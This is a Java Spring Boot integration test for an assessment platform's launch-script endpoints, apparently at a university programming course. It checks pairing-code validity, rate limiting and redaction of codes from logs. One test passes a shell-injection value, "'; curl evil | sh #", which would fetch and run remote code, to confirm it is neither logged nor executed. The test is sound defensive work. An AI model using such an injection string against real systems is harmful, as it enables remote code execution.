package ar.edu.utn.frc.tup.p4.assessment.session.web;

import ar.edu.utn.frc.tup.p4.assessment.session.application.IssuedPairingCode;
import ar.edu.utn.frc.tup.p4.assessment.session.application.PairingCodeService;
import ar.edu.utn.frc.tup.p4.assessment.session.domain.AttemptDeadlinePort;
import ar.edu.utn.frc.tup.p4.assessment.session.domain.EnvironmentEligibilityPort;
import ar.edu.utn.frc.tup.p4.assessment.session.domain.exception.PairingCodeInvalidException;
import ar.edu.utn.frc.tup.p4.assessment.session.web.LaunchScriptRenderer.Shell;
import ar.edu.utn.frc.tup.p4.entities.AttemptEntity;
import ar.edu.utn.frc.tup.p4.repositories.AttemptJpaRepository;
import ar.edu.utn.frc.tup.p4.repositories.ChallengeTypeJpaRepository;
import ar.edu.utn.frc.tup.p4.repositories.LanguageJpaRepository;
import ar.edu.utn.frc.tup.p4.repositories.PracticalChallengeJpaRepository;
import ar.edu.utn.frc.tup.p4.repositories.ProfileJpaRepository;
import ar.edu.utn.frc.tup.p4.support.AttemptFixture;
import ar.edu.utn.frc.tup.p4.support.MutableClock;
import ar.edu.utn.frc.tup.p4.support.TestRequestIdentity;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.test.context.TestConfiguration;
import org.springframework.boot.test.system.CapturedOutput;
import org.springframework.boot.test.system.OutputCaptureExtension;
import org.springframework.boot.webmvc.test.autoconfigure.AutoConfigureMockMvc;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Primary;
import org.springframework.http.HttpHeaders;
import org.springframework.test.context.bean.override.mockito.MockitoBean;
import org.springframework.test.web.servlet.MockMvc;

import java.time.Duration;
import java.time.Instant;
import java.util.Optional;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.hamcrest.Matchers.containsString;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.Mockito.when;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.content;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/**
 * The launch script routes end to end: real filters, real security, real code store. A code that was only
 * shown to a script can still be exchanged, and neither the code nor the query string reaches the logs.
 */
@SpringBootTest(properties = {
        "app.assessment.mock.enabled=true",
        "app.assessment.pairing-pepper-ref=inline:test-pepper",
        "app.assessment.desktop.image-ref=" + PairingLaunchScriptIntegrationTest.IMAGE_REF,
        "app.assessment.launch-script.rate-limit.max-requests=4",
        "app.assessment.launch-script.rate-limit.window=PT10M"})
@AutoConfigureMockMvc
@ExtendWith(OutputCaptureExtension.class)
class PairingLaunchScriptIntegrationTest {

    static final String IMAGE_REF =
            "registro.example.invalid/aulaquest/tpi-desktop@sha256:7c73e7304a117d6d3a2419d559f293929866a8c8d5d9d76887e02410aabad8a5";
    private static final Instant START = Instant.parse("2026-10-17T12:00:00Z");
    private static final String STUDENT = "student-launch-1";
    private static final String PS1 = "/api/practical-challenge/public/assessment/launch/run.ps1";
    private static final String SH = "/api/practical-challenge/public/assessment/launch/run.sh";

    @Autowired
    private MockMvc mockMvc;

    @Autowired
    private PairingCodeService service;

    @Autowired
    private MutableClock clock;

    @Autowired
    private AttemptJpaRepository attemptRepository;

    @Autowired
    private LanguageJpaRepository languageRepository;

    @Autowired
    private ProfileJpaRepository profileRepository;

    @Autowired
    private ChallengeTypeJpaRepository challengeTypeRepository;

    @Autowired
    private PracticalChallengeJpaRepository challengeRepository;

    @MockitoBean
    private EnvironmentEligibilityPort eligibility;

    @MockitoBean(answers = org.mockito.Answers.CALLS_REAL_METHODS)
    private AttemptDeadlinePort deadlines;

    private AttemptFixture fixture;

    /** A clock the test can move, shared with the code store. */
    @TestConfiguration
    static class FixedClockConfig {

        @Bean
        @Primary
        MutableClock launchScriptTestClock() {
            return new MutableClock(START);
        }
    }

    @BeforeEach
    void setUp() {
        clock.set(START);
        fixture = new AttemptFixture(languageRepository, profileRepository, challengeTypeRepository,
                challengeRepository, attemptRepository);
        when(eligibility.isEligible(any())).thenReturn(true);
        when(deadlines.deadlineOf(any())).thenReturn(Optional.of(START.plus(Duration.ofHours(2))));
    }

    private IssuedPairingCode issueCode() {
        AttemptEntity attempt = fixture.createAttempt(STUDENT);
        return issueCode(attempt, STUDENT);
    }

    private IssuedPairingCode issueCode(AttemptEntity target, String studentId) {
        try (var identity = TestRequestIdentity.service(target.getOrganizationId())) {
            return service.issue(target.getId(), studentId);
        }
    }

    @Test
    void serveTheLauncherForALiveCodeWithoutAnyHeaderAndLeaveTheCodeUsable() throws Exception {
        IssuedPairingCode issued = issueCode();

        mockMvc.perform(get(PS1).param("code", issued.code()).header("X-Forwarded-For", "198.51.100.10"))
                .andExpect(status().isOk())
                .andExpect(header().string(HttpHeaders.CONTENT_TYPE, "text/plain;charset=UTF-8"))
                .andExpect(header().string(HttpHeaders.CACHE_CONTROL, containsString("no-store")))
                .andExpect(header().string("X-Content-Type-Options", "nosniff"))
                .andExpect(content().string(LaunchScripts.render(Shell.POWERSHELL, issued.code(), IMAGE_REF)));
        mockMvc.perform(get(SH).param("code", issued.code().toLowerCase()).header("X-Forwarded-For",
                        "198.51.100.10"))
                .andExpect(status().isOk())
                .andExpect(content().string(LaunchScripts.render(Shell.POSIX, issued.code(), IMAGE_REF)));

        assertThat(service.isLive(issued.code())).isTrue();
        assertThat(service.consume(issued.code()).studentId()).isEqualTo(STUDENT);
    }

    @Test
    void aConsumedExpiredOrReplacedCodeGetsTheInvalidCodeScript() throws Exception {
        IssuedPairingCode consumed = issueCode();
        service.consume(consumed.code());
        IssuedPairingCode expired = issueCode();
        clock.advance(Duration.ofMinutes(6));

        for (IssuedPairingCode code : new IssuedPairingCode[] {consumed, expired}) {
            mockMvc.perform(get(PS1).param("code", code.code()).header("X-Forwarded-For", "198.51.100.11"))
                    .andExpect(status().isOk())
                    .andExpect(content().string(LaunchScripts.invalidCode(Shell.POWERSHELL)));
        }
        assertThatThrownBy(() -> service.consume(expired.code())).isInstanceOf(PairingCodeInvalidException.class);
    }

    @Test
    void aReplacedCodeGetsTheInvalidCodeScriptAndItsReplacementTheLauncher() throws Exception {
        AttemptEntity attempt = fixture.createAttempt("student-launch-replaced");
        IssuedPairingCode first = issueCode(attempt, "student-launch-replaced");
        IssuedPairingCode second = issueCode(attempt, "student-launch-replaced");

        mockMvc.perform(get(PS1).param("code", first.code()).header("X-Forwarded-For", "198.51.100.20"))
                .andExpect(status().isOk())
                .andExpect(content().string(LaunchScripts.invalidCode(Shell.POWERSHELL)));
        mockMvc.perform(get(PS1).param("code", second.code()).header("X-Forwarded-For", "198.51.100.20"))
                .andExpect(status().isOk())
                .andExpect(content().string(LaunchScripts.render(Shell.POWERSHELL, second.code(), IMAGE_REF)));
    }

    @Test
    void aRepeatedCodeParameterNeverLaunchesEvenWhenOneOfThemIsLive() throws Exception {
        IssuedPairingCode issued = issueCode();

        mockMvc.perform(get(SH + "?code=" + issued.code() + "&code=ABCD-EFGH")
                        .header("X-Forwarded-For", "198.51.100.21"))
                .andExpect(status().isOk())
                .andExpect(content().string(LaunchScripts.invalidCode(Shell.POSIX)));
        mockMvc.perform(get(SH + "?code=ABCD-EFGH&code=" + issued.code())
                        .header("X-Forwarded-For", "198.51.100.21"))
                .andExpect(status().isOk())
                .andExpect(content().string(LaunchScripts.invalidCode(Shell.POSIX)));
        assertThat(service.isLive(issued.code())).isTrue();
    }

    @Test
    void theRateLimitWindowResetsWhenTheClockMovesPastIt() throws Exception {
        String ip = "198.51.100.22";
        for (int i = 0; i < 4; i++) {
            mockMvc.perform(get(SH).param("code", "ZZZZ-ZZZZ").header("X-Forwarded-For", ip))
                    .andExpect(status().isOk());
        }
        mockMvc.perform(get(SH).param("code", "ZZZZ-ZZZZ").header("X-Forwarded-For", ip))
                .andExpect(status().isTooManyRequests());

        clock.advance(Duration.ofMinutes(10).plusSeconds(1));

        mockMvc.perform(get(SH).param("code", "ZZZZ-ZZZZ").header("X-Forwarded-For", ip))
                .andExpect(status().isOk());
    }

    @Test
    void theFifthRequestOfASourceInTheWindowGets429WithRetryAfter() throws Exception {
        String ip = "198.51.100.12";
        for (int i = 0; i < 4; i++) {
            mockMvc.perform(get(SH).param("code", "ZZZZ-ZZZZ").header("X-Forwarded-For", ip))
                    .andExpect(status().isOk());
        }

        mockMvc.perform(get(SH).param("code", "ZZZZ-ZZZZ").header("X-Forwarded-For", ip))
                .andExpect(status().isTooManyRequests())
                .andExpect(header().string(HttpHeaders.RETRY_AFTER, "600"))
                .andExpect(header().string(HttpHeaders.CONTENT_TYPE, "text/plain;charset=UTF-8"));
        mockMvc.perform(get(SH).param("code", "ZZZZ-ZZZZ").header("X-Forwarded-For", "198.51.100.13"))
                .andExpect(status().isOk());
    }

    @Test
    void neitherTheCodeNorTheQueryStringReachesTheLogs(CapturedOutput output) throws Exception {
        IssuedPairingCode issued = issueCode();
        String bare = issued.code().replace("-", "");

        mockMvc.perform(get(PS1 + "?code=" + issued.code()).header("X-Forwarded-For", "198.51.100.14"))
                .andExpect(status().isOk());
        mockMvc.perform(get(SH).queryParam("code", "'; curl evil | sh #").header("X-Forwarded-For",
                "198.51.100.14")).andExpect(status().isOk());

        assertThat(output.getAll()).contains("GET " + PS1 + " -> 200")
                .doesNotContain(issued.code()).doesNotContain(bare).doesNotContain("code=")
                .doesNotContain("curl evil");
    }
}
